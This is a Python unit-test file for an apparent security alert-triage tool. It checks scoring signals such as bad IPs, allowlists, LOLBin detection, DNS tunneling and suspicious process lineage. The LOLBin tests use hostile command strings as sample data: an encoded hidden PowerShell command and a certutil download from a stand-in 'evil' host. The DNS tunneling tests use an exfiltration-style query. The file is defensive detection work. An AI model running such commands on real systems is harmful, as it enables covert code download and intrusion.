import unittest
import sys
import os
sys.path.insert(0, os.path.dirname(os.path.dirname(__file__)))

import config
import datetime as dt

from sift.core.checks import (
    _wilson_lower_bound, _ip_in_list, _shannon_entropy, _min_distinct_ip_gap_minutes,
    check_severity, check_critical_asset, check_bad_ip, check_bad_hash,
    check_off_hours, check_new_source_for_user, check_velocity,
    check_allowlisted_ip, check_allowlisted_user, check_allowlisted_hash,
    check_noisy_rule, check_duplicate_flood, check_threat_feed_ip, check_tor_exit,
    check_lolbin, check_dns_tunneling, check_process_lineage,
)


def _ctx(**kw):
    base = {
        "hour": None, "rule_stats": None, "rule_target_stats": None,
        "rule_activity": None, "duplicate_count": 0, "ip_intel": None,
        "ip_feed_hit": None, "hash_intel": None,
        "user_history": {"total": 0, "seen_this_ip": False},
        "recent_ips": set(),
        "recent_ip_events": [],
    }
    base.update(kw)
    return base


class TestWilsonLowerBound(unittest.TestCase):

    def test_zero_total(self):
        self.assertEqual(_wilson_lower_bound(0, 0, 1.96), 0.0)

    def test_zero_successes(self):
        self.assertAlmostEqual(_wilson_lower_bound(0, 10, 1.96), 0.0, places=10)

    def test_all_fp(self):
        lb = _wilson_lower_bound(10, 10, 1.96)
        self.assertGreater(lb, 0.7)
        self.assertLessEqual(lb, 1.0)

    def test_conservative_with_few_samples(self):
        lb_few = _wilson_lower_bound(1, 1, 1.96)
        lb_many = _wilson_lower_bound(100, 100, 1.96)
        self.assertLess(lb_few, lb_many)


class TestIpInList(unittest.TestCase):

    def test_exact_match(self):
        self.assertTrue(_ip_in_list("1.2.3.4", ["1.2.3.4"]))

    def test_cidr_match(self):
        self.assertTrue(_ip_in_list("192.168.1.50", ["192.168.1.0/24"]))

    def test_cidr_no_match(self):
        self.assertFalse(_ip_in_list("10.0.0.1", ["192.168.1.0/24"]))

    def test_invalid_ip_returns_false(self):
        self.assertFalse(_ip_in_list("not-an-ip", ["1.2.3.4"]))

    def test_empty_list(self):
        self.assertFalse(_ip_in_list("1.2.3.4", []))


class TestCheckSeverity(unittest.TestCase):

    def test_zero_level_returns_none(self):
        self.assertIsNone(check_severity({"rule_level": 0}, _ctx()))

    def test_positive_level_scores(self):
        line = check_severity({"rule_level": 5}, _ctx())
        self.assertIsNotNone(line)
        self.assertEqual(line["points"], 5 * config.WEIGHTS["severity_multiplier"])

    def test_missing_level_returns_none(self):
        self.assertIsNone(check_severity({}, _ctx()))


class TestCheckCriticalAsset(unittest.TestCase):

    def test_match(self):
        line = check_critical_asset({"target": "DC01"}, _ctx())
        self.assertIsNotNone(line)
        self.assertEqual(line["points"], config.WEIGHTS["critical_asset"])

    def test_no_match(self):
        self.assertIsNone(check_critical_asset({"target": "workstation-01"}, _ctx()))

    def test_no_target(self):
        self.assertIsNone(check_critical_asset({}, _ctx()))


class TestCheckBadIp(unittest.TestCase):

    def test_high_confidence(self):
        ctx = _ctx(ip_intel={"abuse_score": 85, "reports": 20})
        line = check_bad_ip({"src_ip": "1.2.3.4"}, ctx)
        self.assertIsNotNone(line)
        self.assertEqual(line["points"], config.WEIGHTS["bad_ip"])

    def test_borderline_half_weight(self):
        ctx = _ctx(ip_intel={"abuse_score": 30, "reports": 5})
        line = check_bad_ip({"src_ip": "1.2.3.4"}, ctx)
        self.assertEqual(line["points"], config.WEIGHTS["bad_ip"] // 2)

    def test_below_threshold(self):
        ctx = _ctx(ip_intel={"abuse_score": 10, "reports": 1})
        self.assertIsNone(check_bad_ip({"src_ip": "1.2.3.4"}, ctx))

    def test_no_intel(self):
        self.assertIsNone(check_bad_ip({"src_ip": "1.2.3.4"}, _ctx()))


class TestCheckBadHash(unittest.TestCase):

    def test_flagged_hash(self):
        ctx = _ctx(hash_intel={"malicious": 15, "total": 72})
        line = check_bad_hash({"file_hash": "abc"}, ctx)
        self.assertIsNotNone(line)
        self.assertEqual(line["points"], config.WEIGHTS["bad_hash"])

    def test_clean_hash(self):
        ctx = _ctx(hash_intel={"malicious": 0, "total": 72})
        self.assertIsNone(check_bad_hash({"file_hash": "abc"}, ctx))


class TestCheckOffHours(unittest.TestCase):

    def test_off_hours(self):
        line = check_off_hours({}, _ctx(hour=2))
        self.assertIsNotNone(line)
        self.assertEqual(line["points"], config.WEIGHTS["off_hours"])

    def test_business_hours(self):
        self.assertIsNone(check_off_hours({}, _ctx(hour=10)))

    def test_no_hour(self):
        self.assertIsNone(check_off_hours({}, _ctx(hour=None)))


class TestCheckNewSourceForUser(unittest.TestCase):

    def test_unfamiliar_source(self):
        ctx = _ctx(user_history={"total": 10, "seen_this_ip": False})
        alert = {"src_user": "bob", "src_ip": "9.9.9.9"}
        line = check_new_source_for_user(alert, ctx)
        self.assertIsNotNone(line)

    def test_familiar_source_no_signal(self):
        ctx = _ctx(user_history={"total": 10, "seen_this_ip": True})
        self.assertIsNone(check_new_source_for_user({"src_user": "bob", "src_ip": "1.2.3.4"}, ctx))

    def test_not_enough_history(self):
        ctx = _ctx(user_history={"total": 1, "seen_this_ip": False})
        self.assertIsNone(check_new_source_for_user({"src_user": "bob", "src_ip": "9.9.9.9"}, ctx))


class TestCheckVelocity(unittest.TestCase):

    def test_velocity_triggered(self):
        ctx = _ctx(recent_ips={"1.1.1.1", "2.2.2.2", "3.3.3.3"})
        alert = {"src_user": "bob", "src_ip": "4.4.4.4"}
        line = check_velocity(alert, ctx)
        self.assertIsNotNone(line)

    def test_few_ips_no_signal(self):
        ctx = _ctx(recent_ips={"1.1.1.1"})
        self.assertIsNone(check_velocity({"src_user": "bob", "src_ip": "1.1.1.1"}, ctx))

    def test_rapid_ip_switch_adds_bonus(self):
        now = dt.datetime.now()
        recent = (now - dt.timedelta(minutes=1)).isoformat(timespec="seconds")
        ctx = _ctx(
            recent_ips={"1.1.1.1", "2.2.2.2"},
            recent_ip_events=[("1.1.1.1", recent), ("2.2.2.2", recent)],
        )
        alert = {"src_user": "bob", "src_ip": "3.3.3.3"}
        line = check_velocity(alert, ctx)
        self.assertIsNotNone(line)
        self.assertEqual(
            line["points"],
            config.WEIGHTS["velocity"] + config.WEIGHTS["velocity_rapid_switch_bonus"],
        )

    def test_slow_ip_switch_no_bonus(self):
        now = dt.datetime.now()
        t1 = (now - dt.timedelta(hours=2)).isoformat(timespec="seconds")
        t2 = (now - dt.timedelta(hours=1)).isoformat(timespec="seconds")
        ctx = _ctx(
            recent_ips={"1.1.1.1", "2.2.2.2"},
            recent_ip_events=[("1.1.1.1", t1), ("2.2.2.2", t2)],
        )
        alert = {"src_user": "bob", "src_ip": "3.3.3.3"}
        line = check_velocity(alert, ctx)
        self.assertIsNotNone(line)
        self.assertEqual(line["points"], config.WEIGHTS["velocity"])

    def test_no_events_no_bonus(self):
        ctx = _ctx(recent_ips={"1.1.1.1", "2.2.2.2", "3.3.3.3"}, recent_ip_events=[])
        alert = {"src_user": "bob", "src_ip": "4.4.4.4"}
        line = check_velocity(alert, ctx)
        self.assertEqual(line["points"], config.WEIGHTS["velocity"])


class TestMinDistinctIpGapMinutes(unittest.TestCase):

    def test_no_events_returns_none(self):
        self.assertIsNone(_min_distinct_ip_gap_minutes([], "1.1.1.1"))

    def test_same_ip_only_returns_none(self):
        now = dt.datetime.now().isoformat(timespec="seconds")
        self.assertIsNone(_min_distinct_ip_gap_minutes([("1.1.1.1", now)], "1.1.1.1"))

    def test_computes_gap_between_different_ips(self):
        t0 = (dt.datetime.now() - dt.timedelta(minutes=5)).isoformat(timespec="seconds")
        gap = _min_distinct_ip_gap_minutes([("1.1.1.1", t0)], "2.2.2.2")
        self.assertIsNotNone(gap)
        self.assertAlmostEqual(gap, 5.0, delta=0.5)

    def test_malformed_timestamp_skipped(self):
        gap = _min_distinct_ip_gap_minutes([("1.1.1.1", "not-a-timestamp")], "2.2.2.2")
        self.assertIsNone(gap)


class TestAllowlists(unittest.TestCase):

    def test_allowlisted_ip(self):
        alert = {"src_ip": "203.0.113.10"}
        line = check_allowlisted_ip(alert, _ctx())
        self.assertIsNotNone(line)
        self.assertLess(line["points"], 0)

    def test_non_allowlisted_ip(self):
        self.assertIsNone(check_allowlisted_ip({"src_ip": "9.9.9.9"}, _ctx()))

    def test_allowlisted_user(self):
        config.ALLOWLIST_USERS.append("_test_svc_account_")
        try:
            line = check_allowlisted_user({"src_user": "_test_svc_account_"}, _ctx())
            self.assertIsNotNone(line)
            self.assertLess(line["points"], 0)
        finally:
            config.ALLOWLIST_USERS.remove("_test_svc_account_")

    def test_allowlisted_hash(self):
        config.ALLOWLIST_HASHES.append("TESTHASH123")
        try:
            line = check_allowlisted_hash({"file_hash": "testhash123"}, _ctx())
            self.assertIsNotNone(line)
        finally:
            config.ALLOWLIST_HASHES.remove("TESTHASH123")


class TestCheckNoisyRule(unittest.TestCase):

    def test_noisy_rule_penalised(self):
        ctx = _ctx(rule_stats={"total": 20, "fp": 18})
        line = check_noisy_rule({"rule_id": "5710"}, ctx)
        self.assertIsNotNone(line)
        self.assertLess(line["points"], 0)

    def test_zero_fp_no_signal(self):
        ctx = _ctx(rule_stats={"total": 20, "fp": 0})
        self.assertIsNone(check_noisy_rule({}, ctx))

    def test_no_stats_no_signal(self):
        self.assertIsNone(check_noisy_rule({}, _ctx()))


class TestCheckDuplicateFlood(unittest.TestCase):

    def test_flood_detected(self):
        ctx = _ctx(duplicate_count=config.DUPLICATE_FLOOD_COUNT)
        line = check_duplicate_flood({}, ctx)
        self.assertIsNotNone(line)
        self.assertLess(line["points"], 0)

    def test_below_threshold(self):
        ctx = _ctx(duplicate_count=config.DUPLICATE_FLOOD_COUNT - 1)
        self.assertIsNone(check_duplicate_flood({}, ctx))


class TestThreatFeedChecks(unittest.TestCase):

    def test_feed_hit(self):
        ctx = _ctx(ip_feed_hit={"feeds": ["feodotracker"]})
        line = check_threat_feed_ip({"src_ip": "1.2.3.4"}, ctx)
        self.assertIsNotNone(line)

    def test_tor_exit_separate(self):
        ctx = _ctx(ip_feed_hit={"feeds": ["tor_exit"]})
        self.assertIsNone(check_threat_feed_ip({"src_ip": "1.2.3.4"}, ctx))
        line = check_tor_exit({"src_ip": "1.2.3.4"}, ctx)
        self.assertIsNotNone(line)

    def test_no_feed_hit(self):
        self.assertIsNone(check_threat_feed_ip({"src_ip": "1.2.3.4"}, _ctx()))


class TestCheckLolbin(unittest.TestCase):

    def test_lolbin_with_suspicious_arg_triggers(self):
        alert = {"command_line": "powershell.exe -nop -w hidden -enc SQBFAFgA"}
        line = check_lolbin(alert, _ctx())
        self.assertIsNotNone(line)
        self.assertEqual(line["points"], config.WEIGHTS["lolbin"])

    def test_lolbin_without_suspicious_arg_no_signal(self):
        # Ordinary, benign powershell.exe usage shouldn't trip the signal alone.
        alert = {"command_line": "powershell.exe -File deploy.ps1"}
        self.assertIsNone(check_lolbin(alert, _ctx()))

    def test_suspicious_arg_without_lolbin_no_signal(self):
        alert = {"command_line": "myapp.exe -enc something"}
        self.assertIsNone(check_lolbin(alert, _ctx()))

    def test_falls_back_to_rule_desc_when_no_command_line(self):
        alert = {"rule_desc": "certutil.exe -urlcache -f downloadstring http://evil"}
        line = check_lolbin(alert, _ctx())
        self.assertIsNotNone(line)

    def test_case_insensitive_match(self):
        alert = {"command_line": "POWERSHELL.EXE -EncodedCommand SQBFAFgA"}
        line = check_lolbin(alert, _ctx())
        self.assertIsNotNone(line)

    def test_no_command_line_or_rule_desc_no_signal(self):
        self.assertIsNone(check_lolbin({}, _ctx()))


class TestShannonEntropy(unittest.TestCase):

    def test_empty_string_is_zero(self):
        self.assertEqual(_shannon_entropy(""), 0.0)

    def test_single_repeated_char_is_zero(self):
        self.assertEqual(_shannon_entropy("aaaaaaaa"), 0.0)

    def test_high_entropy_string_scores_higher_than_low_entropy(self):
        low = _shannon_entropy("aaaabbbb")
        high = _shannon_entropy("a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f4")
        self.assertGreater(high, low)


class TestCheckDnsTunneling(unittest.TestCase):

    # 48-char hex-like label — a realistic encoded-payload chunk.
    TUNNEL_QUERY = "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f4.evil-tunnel.example.com"
    # Ordinary long, hyphenated, multi-word hostname — must NOT trigger even
    # though its raw character-level entropy is close to the tunneling case.
    LEGIT_LONG_HOSTNAME = "static-assets-cdn-us-east-1-prod-cluster-nodes.mycompany.com"

    def test_high_entropy_long_label_triggers(self):
        line = check_dns_tunneling({"dns_query": self.TUNNEL_QUERY}, _ctx())
        self.assertIsNotNone(line)
        self.assertEqual(line["points"], config.WEIGHTS["dns_tunneling"])

    def test_ordinary_hyphenated_hostname_does_not_trigger(self):
        # Would false-positive on raw entropy alone (~3.6-3.9 bits/char) —
        # the hyphen/underscore filter is what rules this out.
        self.assertIsNone(check_dns_tunneling({"dns_query": self.LEGIT_LONG_HOSTNAME}, _ctx()))

    def test_short_query_does_not_trigger(self):
        self.assertIsNone(check_dns_tunneling({"dns_query": "mail.example.com"}, _ctx()))

    def test_low_entropy_long_label_does_not_trigger(self):
        query = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.example.com"
        self.assertIsNone(check_dns_tunneling({"dns_query": query}, _ctx()))

    def test_no_dns_query_no_signal(self):
        self.assertIsNone(check_dns_tunneling({}, _ctx()))
        self.assertIsNone(check_dns_tunneling({"dns_query": None}, _ctx()))


class TestCheckProcessLineage(unittest.TestCase):

    def test_specific_suspicious_pair_triggers(self):
        alert = {
            "parent_process": "C:\\...\\WINWORD.EXE",
            "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        }
        line = check_process_lineage(alert, _ctx())
        self.assertIsNotNone(line)
        self.assertEqual(line["points"], config.WEIGHTS["process_lineage"])

    def test_general_office_parent_lolbin_child_triggers(self):
        # Not one of the specific SUSPICIOUS_LINEAGE pairs, but excel.exe is an
        # office parent and rundll32.exe is a known LOLBin.
        alert = {"parent_process": "excel.exe", "image": "rundll32.exe"}
        line = check_process_lineage(alert, _ctx())
        self.assertIsNotNone(line)

    def test_ordinary_lineage_no_signal(self):
        alert = {"parent_process": "explorer.exe", "image": "notepad.exe"}
        self.assertIsNone(check_process_lineage(alert, _ctx()))

    def test_office_parent_with_ordinary_child_no_signal(self):
        alert = {"parent_process": "winword.exe", "image": "splwow64.exe"}
        self.assertIsNone(check_process_lineage(alert, _ctx()))

    def test_case_insensitive_match(self):
        alert = {"parent_process": "WINWORD.EXE", "image": "POWERSHELL.EXE"}
        self.assertIsNotNone(check_process_lineage(alert, _ctx()))

    def test_missing_parent_or_child_no_signal(self):
        self.assertIsNone(check_process_lineage({"image": "powershell.exe"}, _ctx()))
        self.assertIsNone(check_process_lineage({"parent_process": "winword.exe"}, _ctx()))
        self.assertIsNone(check_process_lineage({}, _ctx()))


if __name__ == "__main__":
    unittest.main()
